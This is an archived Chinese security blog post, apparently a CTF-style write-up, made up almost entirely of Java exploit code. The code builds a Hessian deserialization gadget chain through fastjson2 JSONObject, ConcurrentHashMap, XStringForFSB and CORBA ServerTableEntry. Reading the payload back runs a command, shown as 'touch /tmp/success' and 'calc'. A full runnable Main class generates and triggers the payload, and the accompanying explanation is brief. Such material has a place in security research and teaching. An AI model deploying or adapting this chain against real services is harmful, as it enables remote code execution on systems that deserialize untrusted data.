---
title: blackhat-JDD-hessian反序列化jdk_fastjson链
author: N1ght
blog_name: N1ght
blog_url: https://www.n1ght.cn/
source_url: https://www.n1ght.cn/2025/08/21/blackhat-JDD-hessian%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96jdk_fastjson%E9%93%BE
published_at: '2025-08-21'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- java
summary: 123456789101112131415161718ServerManagerImpl serverManager = (ServerManagerImpl) unsafe.allocateInstance(ServerManagerImpl.class);
  HashMap<Integer, ServerTableE...
license: 版权归原作者所有
content_hash: sha256:9586be1e8fb010b1ef9f12a566ad877c5c65c849a4874b7bc83fbef680ceb5f5
---

> **原文标题**：blackhat-JDD-hessian反序列化jdk_fastjson链
> **作者 / 博客**：N1ght（[N1ght](https://www.n1ght.cn/)）
> **原文链接**：<https://www.n1ght.cn/2025/08/21/blackhat-JDD-hessian%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96jdk_fastjson%E9%93%BE>
> **发布日期**：2025-08-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```java
ServerManagerImpl serverManager = (ServerManagerImpl) unsafe.allocateInstance(ServerManagerImpl.class);
      HashMap<Integer, ServerTableEntry> hashMap =new HashMap<>();
      ServerTableEntry serverTableEntry = (ServerTableEntry) unsafe.allocateInstance(ServerTableEntry.class);
      hashMap.put(1,serverTableEntry);
      ReflectTools.setFieldValue(serverTableEntry,"state" ,2);
      ReflectTools.setFieldValue(serverTableEntry, "activateRetryCount",0);
      ReflectTools.setFieldValue(serverTableEntry, "debug", false);
      ReflectTools.setFieldValue(serverTableEntry, "activationCmd", "touch /tmp/success");

      Object process = unsafe.allocateInstance(Class.forName("java.lang.UNIXProcess"));
      ReflectTools.setFieldValue(process, "hasExited", true);
      ReflectTools.setFieldValue(serverTableEntry, "process", process);
      ReflectTools.setFieldValue(serverManager, "serverTable", hashMap);
      JSONArray objects = new JSONArray(serverManager);
      BadAttributeValueExpException bad = new BadAttributeValueExpException(null);
      ReflectTools.setFieldValue(bad, "val", objects);
      ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
      new ObjectOutputStream(byteArrayOutputStream).writeObject(bad);
```

但是我在序列化JSONArray的时候出现了一些问题

![](./images/01.webp)

Exception in thread “main” java.io.NotSerializableException: com.sun.corba.se.impl.activation.ServerTableEntry

我该如何去解决它

发现他是hessian反序列化

```java
package com.n1ght;
import com.alibaba.fastjson2.JSONObject;
import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;
import com.caucho.hessian.io.SerializerFactory;
import com.sun.corba.se.impl.activation.ServerManagerImpl;
import com.sun.corba.se.impl.activation.ServerTableEntry;

import com.sun.org.apache.xpath.internal.objects.XStringForFSB;
import sun.reflect.ReflectionFactory;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.lang.reflect.*;
import java.util.HashMap;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;

import static com.sun.org.apache.xalan.internal.xsltc.compiler.Constants.CHARACTERS;

public class Main {
    public static void main(String[] args) throws Exception {
        ServerManagerImpl serverManager = createWithObjectNoArgsConstructor(ServerManagerImpl.class);
        HashMap<Integer, ServerTableEntry> hashMap =new HashMap<>();
        ServerTableEntry serverTableEntry = createWithObjectNoArgsConstructor(ServerTableEntry.class);
        hashMap.put(1,serverTableEntry);
        setFieldValue(serverTableEntry, "state",2);
        setFieldValue(serverTableEntry, "activateRetryCount",0);
        setFieldValue(serverTableEntry, "debug", false);
        setFieldValue(serverTableEntry, "activationCmd", "calc");

//        Object process = createWithObjectNoArgsConstructor(Class.forName("java.lang.UNIXProcess"));
//        setFieldValue(process, "hasExited", true);
//        setFieldValue(serverTableEntry, "process", process);
//
//        setFieldValue(serverManager, "serverTable", hashMap);
        Object process = createWithObjectNoArgsConstructor(Class.forName("java.lang.ProcessImpl"));
        setFieldValue(process, "handle", 6);
        setFieldValue(serverTableEntry, "process", process);
        setFieldValue(serverManager, "serverTable", hashMap);
        JSONObject jsonObject = new JSONObject();
        jsonObject.put("key", serverManager);
        XStringForFSB xStringForFSB = createWithoutConstructor(XStringForFSB.class);
        setFieldValue(xStringForFSB, "m_strCache", generateRandomString());
        Object conEntry1 = createWithObjectNoArgsConstructor(Class.forName("java.util.concurrent.ConcurrentHashMap$MapEntry"));
        Object conEntry2 = createWithObjectNoArgsConstructor(Class.forName("java.util.concurrent.ConcurrentHashMap$MapEntry"));
        setFieldValue(conEntry1, "key", xStringForFSB);
        setFieldValue(conEntry1, "val", jsonObject);
        setFieldValue(conEntry2, "key", jsonObject);
        setFieldValue(conEntry2, "val", xStringForFSB);
        ConcurrentHashMap s = new ConcurrentHashMap();
        setFieldValue(s, "sizeCtl", 2);
        Class nodeC;
        try {
            nodeC = Class.forName("java.util.concurrent.ConcurrentHashMap$Node");
        }
        catch ( ClassNotFoundException e ) {
            nodeC = Class.forName("java.util.concurrent.ConcurrentHashMap$Entry");
        }
        Constructor nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        setAccessible(nodeCons);
        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, conEntry1, conEntry1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, conEntry2, conEntry2, null));
        setFieldValue(s, "table", tbl);
        Field table = ConcurrentHashMap.class.getDeclaredField("table");
        table.setAccessible(true);
        table.set(s, tbl);
        System.setProperty("com.sun.jndi.ldap.object.trustURLCodebase", "true");
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        Hessian2Output out = new Hessian2Output(byteArrayOutputStream);

        SerializerFactory sf = new SerializerFactory();
        sf.setAllowNonSerializable(true);
        out.setSerializerFactory(sf);
        out.writeObject(s);
        out.flush();
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(byteArrayOutputStream.toByteArray());
        new Hessian2Input(byteArrayInputStream).readObject();
    }
    public static String generateRandomString() {
        Random random = new Random();
        int length = random.nextInt(20)+1;
        StringBuilder sb = new StringBuilder(length);

        for (int i = 0; i < length; i++) {
            int index = random.nextInt(CHARACTERS.length());
            char randomChar = CHARACTERS.charAt(index);
            sb.append(randomChar);
        }

        return sb.toString();
    }
    public static void setFieldValue(final Object obj, final String fieldName, final Object value) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        field.set(obj, value);
    }
    public static <T> T createWithoutConstructor ( Class<T> classToInstantiate )
            throws NoSuchMethodException, InstantiationException, IllegalAccessException, InvocationTargetException {
        return createWithConstructor(classToInstantiate, Object.class, new Class[0], new Object[0]);
    }
    public static <T> T createWithObjectNoArgsConstructor(Class<T> clzToInstantiate) {

        T resObject = null;
        try{
            resObject = createWithConstructor(clzToInstantiate, Object.class, new Class[0], new Object[0]);
        } catch (NoSuchMethodException | InstantiationException | IllegalAccessException | InvocationTargetException e) {
        }

        return resObject;
    }
    public static <T> T createWithConstructor ( Class<T> classToInstantiate, Class<? super T> constructorClass, Class<?>[] consArgTypes, Object[] consArgs )
            throws NoSuchMethodException, InstantiationException, IllegalAccessException, InvocationTargetException {
        Constructor<? super T> objCons = constructorClass.getDeclaredConstructor(consArgTypes);
        setAccessible(objCons);
        Constructor<?> sc = ReflectionFactory.getReflectionFactory().newConstructorForSerialization(classToInstantiate, objCons);
        setAccessible(sc);
        return (T)sc.newInstance(consArgs);
    }
    public static Field getField(final Class<?> clazz, final String fieldName) {
        Field field = null;
        try {
            field = clazz.getDeclaredField(fieldName);
            setAccessible(field);
        }
        catch (NoSuchFieldException ex) {
            if (clazz.getSuperclass() != null)
                field = getField(clazz.getSuperclass(), fieldName);
        }
        return field;
    }
    public static void setAccessible(AccessibleObject member) {
        String versionStr = System.getProperty("java.version");
        int javaVersion = Integer.parseInt(versionStr.split("\\.")[0]);

            // not possible to quiet runtime warnings anymore...
            // see https://bugs.openjdk.java.net/browse/JDK-8210522
            // to understand impact on Permit (i.e. it does not work
            // anymore with Java >= 12)
            member.setAccessible(true);
    }
}
```
